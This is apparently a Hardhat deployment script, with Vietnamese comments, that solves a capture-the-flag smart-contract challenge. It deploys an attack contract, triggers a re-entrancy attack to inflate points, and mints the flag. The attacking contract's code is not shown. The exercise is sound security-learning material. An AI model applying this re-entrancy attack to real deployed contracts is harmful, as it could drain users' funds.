import { HardhatRuntimeEnvironment } from "hardhat/types";
import { DeployFunction } from "hardhat-deploy/types";
import { Contract } from "ethers";

const solveChallenge5: DeployFunction = async function (hre: HardhatRuntimeEnvironment) {
  const { deployer } = await hre.getNamedAccounts();
  const { deploy } = hre.deployments;

  console.log("🏁 Solving Challenge 5...");

  // Lấy contract challenge gốc
  const challenge5: Contract = await hre.ethers.getContract("Challenge5", deployer);

  // Deploy contract tấn công
  await deploy("Challenge5Solution", {
    from: deployer,
    args: [await challenge5.getAddress()], // Truyền địa chỉ mục tiêu
    log: true,
  });

  const solutionContract: Contract = await hre.ethers.getContract("Challenge5Solution", deployer);

  // Reset điểm để đảm bảo script có thể chạy lại nhiều lần
  console.log("1. Resetting points...");
  const resetTx = await challenge5.resetPoints();
  await resetTx.wait();

  // Bắt đầu cuộc tấn công re-entrancy
  console.log("2. Starting the re-entrancy attack...");
  const attackTx = await solutionContract.startAttack();
  await attackTx.wait();
  console.log("   -> Attack finished, points should now be 10.");

  // Mint cờ sau khi đã có đủ điểm
  console.log("3. Minting the flag...");
  const mintTx = await challenge5.mintFlag();
  await mintTx.wait();

  console.log("🎉 Challenge 5 solved successfully!");
};

export default solveChallenge5;
solveChallenge5.tags = ["solution5"];
